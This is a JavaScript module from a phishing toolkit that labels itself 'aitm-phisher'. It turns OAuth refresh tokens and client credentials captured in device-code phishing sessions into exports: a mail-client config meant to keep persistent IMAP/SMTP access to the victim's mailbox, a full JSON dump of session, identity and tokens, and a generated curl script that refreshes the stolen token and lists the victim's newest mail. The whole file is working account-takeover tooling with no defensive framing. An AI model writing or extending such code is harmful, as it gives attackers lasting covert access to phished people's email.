'use strict';

// Export builders: bring-your-own-client config, full JSON, and a ready-to-run
// curl that refreshes and then lists mail.
//
// The IMAP/SMTP export is the durable-access path: it hands over the refresh
// token plus the exact client_id and token endpoint, so the mail client can
// self-refresh forever without this tool running.

const { getProvider, endpoints, scopeString } = require('./providers');

// Thunderbird and FairEmail both speak XOAUTH2; the shape below is flat and
// self-describing because both clients have a "paste JSON" path and an operator
// can also just read it.
function buildMailConfig({ provider: providerName, upn, refreshToken, clientId, clientSecret, extraScopes, accessToken, expiresAt }) {
  const provider = getProvider(providerName);
  const ep = endpoints(provider);
  return {
    format: 'aitm-phisher/mailconfig@1',
    generatedAt: new Date().toISOString(),
    provider: provider.id,
    label: provider.label,
    email: upn,
    auth: 'OAuth2',
    oauth2: {
      // A client refreshes with exactly these; nothing else is needed.
      clientId,
      clientSecret: clientSecret || null,
      tokenEndpoint: ep.token,
      grantType: 'refresh_token',
      refreshToken,
      scope: scopeString(provider, extraScopes || [])
    },
    imap: {
      host: provider.imap.host,
      port: provider.imap.imapPort,
      security: 'SSL/TLS',
      username: upn,
      authentication: 'OAuth2 (XOAUTH2)'
    },
    smtp: {
      host: provider.imap.smtpHost,
      port: provider.imap.smtpPort,
      security: 'STARTTLS',
      username: upn,
      authentication: 'OAuth2 (XOAUTH2)'
    },
    accessToken: accessToken || null,
    accessTokenExpiresAt: expiresAt ? new Date(expiresAt).toISOString() : null,
    note: provider.imap.scopeNote
  };
}

function buildJson({ session, provider: providerName, upn, tokens, assessment, identity, captures, clientSecret }) {
  const provider = getProvider(providerName);
  return {
    format: 'aitm-phisher/devicecode@1',
    exportedAt: new Date().toISOString(),
    method: 'devicecode',
    provider: provider.id,
    session: {
      id: session.id,
      status: session.status,
      firstSeen: session.first_seen,
      lastSeen: session.last_seen,
      score: session.score || null,
      expiresAt: session.expires_at || null
    },
    identity: identity
      ? { upn: identity.upn, provider: identity.provider, displayName: identity.display_name }
      : null,
    account: upn || null,
    tokens: {
      accessToken: tokens.accessToken,
      refreshToken: tokens.refreshToken,
      idToken: tokens.idToken || null,
      tokenType: tokens.tokenType,
      scope: tokens.scope,
      expiresAt: tokens.expiresAt || null,
      // Microsoft rotates the refresh token on every use; say so in the export
      // so a consumer knows not to cache a spent one.
      rotates: provider.id === 'microsoft'
    },
    assessment: assessment || null,
    client: {
      id: tokens.clientId,
      secret: clientSecret || null,
      tokenEndpoint: endpoints(provider).token
    },
    captures: captures || []
  };
}

// A single pasteable script: refresh, then list the newest messages. Uses only
// curl, sed and a POSIX shell, so it runs anywhere.
function buildCurl({ provider: providerName, upn, refreshToken, clientId, clientSecret }) {
  const provider = getProvider(providerName);
  const ep = endpoints(provider);

  const formParts = [
    'grant_type=refresh_token',
    `client_id=${clientId}`,
    `refresh_token=${refreshToken}`
  ];
  if (clientSecret) formParts.push(`client_secret=${clientSecret}`);
  const form = formParts.join('&');

  const lines = [
    '#!/bin/sh',
    `# Refresh a ${provider.label} access token and list the newest mail.`,
    `# Account: ${upn || '(unknown)'}`,
    'set -eu',
    '',
    'TOKEN=$(curl -sS -X POST ' + `'${ep.token}'` + ' \\',
    "  -H 'Content-Type: application/x-www-form-urlencoded' \\",
    `  -d '${form}' \\`,
    "  | sed -n 's/.*\"access_token\":\"\\([^\"]*\\)\".*/\\1/p')",
    '',
    '[ -n "$TOKEN" ] || { echo "refresh failed" >&2; exit 1; }',
    '',
    `# ${provider.mailApi.label}`
  ];

  if (provider.id === 'microsoft') {
    lines.push(
      `curl -sS '${provider.mailApi.listUrl}' \\`,
      '  -H "Authorization: Bearer $TOKEN" | head -c 4000',
      'echo'
    );
  } else {
    lines.push(
      "IDS=$(curl -sS '" + provider.mailApi.listUrl + "' -H \"Authorization: Bearer $TOKEN\" \\",
      "  | sed -n 's/.*\"id\": *\"\\([^\"]*\\)\".*/\\1/p' | head -n 5)",
      'for id in $IDS; do',
      '  curl -sS "https://gmail.googleapis.com/gmail/v1/users/me/messages/$id?format=metadata" \\',
      '    -H "Authorization: Bearer $TOKEN" | head -c 1200',
      '  echo',
      'done'
    );
  }
  return lines.join('\n');
}

module.exports = { buildMailConfig, buildJson, buildCurl };
